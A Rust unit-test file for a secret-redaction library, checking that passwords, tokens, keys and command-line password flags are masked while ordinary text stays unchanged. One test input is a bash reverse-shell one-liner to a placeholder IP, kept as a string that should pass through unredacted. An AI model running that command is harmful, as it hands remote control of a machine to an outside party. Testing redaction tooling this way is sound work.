// SPDX-License-Identifier: Apache-2.0
use vigil_store::redact::{redact, redact_argv, MASK};

#[test]
fn key_value_secrets() {
    for (input, keep) in [
        ("--password=hunter2", "--password="),
        ("password=hunter2&x=1", "password="),
        ("DB_PASSWD=hunter2", "DB_PASSWD="),
        ("api_key=abc123def", "api_key="),
        ("--token=abcdef123456", "--token="),
        ("client_secret=s3cr3t", "client_secret="),
    ] {
        let r = redact(input);
        assert!(r.starts_with(keep) && r.contains(MASK) && !r.contains("hunter2") && !r.contains("abc123") && !r.contains("s3cr3t"), "{input} -> {r}");
    }
    assert!(redact("password=hunter2&x=1").ends_with("&x=1"), "only the value is masked");
}

#[test]
fn credentials_in_urls_and_headers() {
    let r = redact("curl https://alice:hunter2@example.com/x");
    assert!(r.contains("alice:") && r.contains("@example.com") && !r.contains("hunter2"), "{r}");
    let r = redact("Authorization: Bearer eyJhbGciOi.eyJzdWIiOi.c2lnbmF0dXJl");
    assert!(!r.contains("eyJ") && r.contains("Bearer"), "{r}");
}

#[test]
fn well_known_token_shapes() {
    for t in ["AKIAIOSFODNN7EXAMPLE", "ghp_1234567890abcdefghijklmnopqrstuvwxyz", "xoxb-1234-5678-abcdefghijkl", "sk-proj-abcdefghijklmnopqrstuvwxyz012345", "glpat-abcdefghijklmnopqrst"] {
        let r = redact(&format!("x {t} y"));
        assert!(!r.contains(t) && r.contains(MASK), "{t} -> {r}");
    }
    assert_eq!(redact("-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----"), MASK);
}

#[test]
fn argv_flags_that_take_a_secret() {
    let r = redact_argv(&["mysql".into(), "-uroot".into(), "-phunter2".into(), "db".into()]);
    assert_eq!(r, vec!["mysql", "-uroot", &format!("-p{MASK}"), "db"]);
    let r = redact_argv(&["sshpass".into(), "-p".into(), "hunter2".into(), "ssh".into(), "host".into()]);
    assert_eq!(r[2], MASK);
    let r = redact_argv(&["curl".into(), "-u".into(), "alice:hunter2".into(), "https://x".into()]);
    assert_eq!(r[2], format!("alice:{MASK}"));
    let r = redact_argv(&["app".into(), "--password".into(), "hunter2".into()]);
    assert_eq!(r[2], MASK);
}

#[test]
fn ordinary_text_is_untouched() {
    for s in ["ls -la /tmp", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "python3 -m http.server 8080", "git commit -m 'fix password reset form'", "/usr/bin/passwd alice", "--passes=3"] {
        assert_eq!(redact(s), s);
    }
    assert_eq!(redact_argv(&["ping".into(), "-p".into(), "ff".into()]), vec!["ping", "-p", "ff"], "-p is a secret only for known tools");
}

fn clean(s: &str) -> bool {
    !s.contains("hunter2") && !s.contains("pw123456")
}

#[test]
fn quoted_and_json_values() {
    for s in [
        "export DB_PASSWORD=\"hunter2\"; run",
        "PGPASSWORD='hunter2' psql",
        "--password=\"hunter2\"",
        "{\"password\":\"hunter2\"}",
        "{\"password\": \"hunter2\", \"user\": \"a\"}",
        "password:  hunter2",
        "MYSQL_PWD=hunter2 mysql",
    ] {
        let r = redact(s);
        assert!(clean(&r) && r.contains(MASK), "{s} -> {r}");
    }
    assert!(redact("{\"password\": \"hunter2\", \"user\": \"a\"}").contains("\"user\": \"a\""));
}

#[test]
fn secrets_inside_shell_strings_and_behind_wrappers() {
    let argv = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<String>>();
    for a in [
        argv(&["bash", "-c", "mysql -phunter2 db && sshpass -p hunter2 ssh h"]),
        argv(&["sh", "-c", "curl -u alice:hunter2 https://x"]),
        argv(&["sudo", "mysql", "-phunter2"]),
        argv(&["env", "A=1", "sshpass", "-p", "hunter2", "ssh", "h"]),
        argv(&["curl", "-ualice:hunter2", "https://x"]),
        argv(&["curl", "--user=alice:hunter2", "https://x"]),
        argv(&["app", "--access-token", "hunter2"]),
        argv(&["openssl", "enc", "-pass", "pass:hunter2"]),
        argv(&["docker", "login", "-u", "me", "-p", "hunter2"]),
        argv(&["redis-cli", "-a", "hunter2"]),
        argv(&["ldapsearch", "-w", "hunter2"]),
        argv(&["psql", "postgres://u:hun/ter2hunter2@db/x"]),
    ] {
        let r = redact_argv(&a).join(" ");
        assert!(clean(&r), "{a:?} -> {r}");
    }
    let r = redact_argv(&argv(&["docker", "run", "-p", "8080:80", "img"])).join(" ");
    assert!(r.contains("8080:80"), "docker run -p is a port: {r}");
}

#[test]
fn ordinary_auth_words_stay_readable() {
    assert_eq!(redact("Basic authentication failed"), "Basic authentication failed");
    assert_eq!(redact("kubectl create token my-service"), "kubectl create token my-service");
}
